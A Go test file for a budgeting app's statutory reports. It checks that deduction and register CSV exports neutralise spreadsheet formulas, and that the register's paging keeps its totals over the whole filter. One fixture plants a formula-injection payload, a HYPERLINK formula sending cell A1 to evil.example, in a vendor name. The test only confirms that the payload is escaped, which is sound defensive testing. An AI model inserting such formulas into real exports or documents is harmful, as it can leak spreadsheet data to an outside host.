package app

// R5-9 (STATREP): the deduction-lines CSV neutralises spreadsheet formulas
// (INT-01, INP-02), and the statutory register pages in SQL with its count,
// totals and tiles taken over the whole filter (PERF-04).

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"fervidbudget/internal/money"
)

// INT-01 / INP-02: every text cell of the deduction-lines CSV goes through
// csvText, as every other export does.
func TestStatrepDeductionCSVNeutralisesFormulas(t *testing.T) {
	s := newAppTestServer(t)
	seedStatutoryReportData(t, s)
	s.loginAdmin()
	const path = "/reports/statutory/deductions.csv?period=2026-10&kind=tds"

	// Positive control: plain values are written as they are.
	plain := s.get(path)
	mustContain(t, "plain deductions CSV", plain,
		"\uFEFFPaid on,Vendor,Section,Rate (%),Project,Request,Payment,Deducted",
		"2026-10-10,Sundaram Electricals,194C,2,Operations Statutory,PR-2026-000901,")
	mustNotContain(t, "plain deductions CSV", plain, "'")

	const vendor = `=HYPERLINK("http://evil.example/?x="&A1,"Open")`
	exec := func(q string, args ...any) {
		t.Helper()
		if _, err := s.st.DB().ExecContext(s.ctx, q, args...); err != nil {
			t.Fatalf("%s: %v", q, err)
		}
	}
	exec(`UPDATE vendors SET name=? WHERE name='Sundaram Electricals'`, vendor)
	exec(`UPDATE payment_deductions SET section='=1+2', rate='+2' WHERE kind='tds'`)
	exec(`UPDATE projects SET name='@SUM(A1)' WHERE name='Operations Statutory'`)

	body := s.get(path)
	mustContain(t, "deductions CSV", body,
		`2026-10-10,"'=HYPERLINK(""http://evil.example/?x=""&A1,""Open"")",'=1+2,'+2,'@SUM(A1),PR-2026-000901,`)
	mustNotContain(t, "deductions CSV", body, `,"=HYPERLINK`, ",=1+2,", ",+2,", ",@SUM")
}

// statrepSeedRegister plants n statutory TDS requests for October 2026, due in
// the future (state "due"), with amounts 1..n rupees and a ₹1 penalty on every
// tenth. It returns their amount and penalty totals.
func statrepSeedRegister(t *testing.T, s *appTestServer, first, n int, status, due string) (amount, penalty int64) {
	t.Helper()
	admin := s.admin()
	for i := 1; i <= n; i++ {
		a, p := int64(i)*100, int64(0)
		if i%10 == 0 {
			p = 100
		}
		s.insertRequest(t, map[string]any{
			"number": requestNumber(first + i), "status": status, "treatment": "budget", "type": "statutory",
			"amount": a, "purpose": "Statutory dues", "vendor_payee": "Income Tax Department (TDS)", "needed_by": due,
			"requester_id": admin.ID, "manager_id": admin.ID, "approved_amount": a, "approved_by": admin.ID, "approved_at": sqlNow,
			"statutory_category": "tds", "statutory_period": "2026-10", "penalty_amount": p, "challan_ref": "",
		})
		amount, penalty = amount+a, penalty+p
	}
	return amount, penalty
}

// statrepRegisterRows counts the register's body rows on a page.
func statrepRegisterRows(body string) int { return strings.Count(body, `<tr class="st-`) }

// PERF-04: the register shows one page of rows, with links either side, and
// its count and totals cover every row the filters match.
func TestStatrepRegisterPagesWithWholeFilterTotals(t *testing.T) {
	s := newAppTestServer(t)
	s.loginAdmin()
	future := time.Now().AddDate(0, 2, 0).Format("2006-01-02")
	amount, penalty := statrepSeedRegister(t, s, 1000, 150, "approved", future)
	overdueAmount, _ := statrepSeedRegister(t, s, 2000, 5, "approved", "2026-09-15")
	const register = "/reports/statutory?from=2026-04&to=2026-11"
	total := money.FormatPaise(amount + overdueAmount)

	first := s.get(register)
	if n := statrepRegisterRows(first); n != statRegisterPageSize {
		t.Fatalf("first page draws %d rows, want %d", n, statRegisterPageSize)
	}
	mustContain(t, "first page", first, fmt.Sprintf("1–%d of 155 shown", statRegisterPageSize), total,
		money.FormatPaise(penalty), fmt.Sprintf("offset=%d", statRegisterPageSize), "Next →")
	mustNotContain(t, "first page", first, "← Previous")

	last := s.get(register + fmt.Sprintf("&offset=%d", statRegisterPageSize))
	if n := statrepRegisterRows(last); n != 155-statRegisterPageSize {
		t.Fatalf("second page draws %d rows, want %d", n, 155-statRegisterPageSize)
	}
	mustContain(t, "second page", last, fmt.Sprintf("%d–155 of 155 shown", statRegisterPageSize+1), total, "← Previous")
	mustNotContain(t, "second page", last, "Next →")

	// An offset past the end shows the last page.
	past := s.get(register + "&offset=99999")
	mustContain(t, "offset past the end", past, fmt.Sprintf("%d–155 of 155 shown", statRegisterPageSize+1), total)

	// The status filter runs before the paging, and narrows the totals.
	overdue := s.get(register + "&status=overdue")
	if n := statrepRegisterRows(overdue); n != 5 {
		t.Fatalf("overdue filter draws %d rows, want 5", n)
	}
	mustContain(t, "overdue filter", overdue, "5 shown", money.FormatPaise(overdueAmount))
	mustNotContain(t, "overdue filter", overdue, "Next →")

	// The tiles count every request whatever page is drawn.
	mustContain(t, "tiles", last, `<span class="metric-label">Overdue</span><span class="metric-value">5</span>`)

	// The CSV is streamed, not paged: it starts with the BOM, holds every
	// row, and neutralises a formula.
	if _, err := s.st.DB().ExecContext(s.ctx, `UPDATE payment_requests SET vendor_payee='=1+2' WHERE number=?`, requestNumber(1001)); err != nil {
		t.Fatal(err)
	}
	csv := s.get("/reports/statutory.csv?from=2026-04&to=2026-11")
	if !strings.HasPrefix(csv, "\uFEFFCategory,Period,") {
		t.Fatalf("register CSV does not start with the BOM and header: %.40q", csv)
	}
	if n := strings.Count(csv, "\n") - 1; n != 155 {
		t.Fatalf("register CSV has %d rows, want 155", n)
	}
	mustContain(t, "register CSV", csv, "TDS,2026-10,Outside budget,'=1+2,")
	mustNotContain(t, "register CSV", csv, ",=1+2,")
}

// An offset past the end of a list with no reachable row lands on the
// first page: no range in the footer and no link back.
func TestStatrepRegisterOffsetWithNothingReached(t *testing.T) {
	s := newAppTestServer(t)
	seedStatutoryReportData(t, s) // every payment is the admin's
	s.loginAdmin()

	empty := s.get("/reports/statutory?from=2020-01&to=2020-01&offset=500")
	mustContain(t, "empty filter", empty, "No statutory payments in this range.")
	mustNotContain(t, "empty filter", empty, "501", "← Previous", "Next →")

	// A reader whose payment scope reaches none of the two requests.
	c := statReportViewer(t, s, "statrepnone@example.test", "Statrep none", "own", reportView, paymentView)
	none := c.get("/reports/statutory?from=2026-04&to=2026-11&offset=500")
	mustContain(t, "scoped reader", none, "0 of 2 shown", "₹1,87,000.00", statOutsideScope)
	mustNotContain(t, "scoped reader", none, "501", "← Previous", "Next →", "PR-2026-000903")

	// Positive control: the admin reaches both, on the one page.
	mustContain(t, "admin", s.get("/reports/statutory?from=2026-04&to=2026-11&offset=500"), "2 shown", "PR-2026-000903")
}
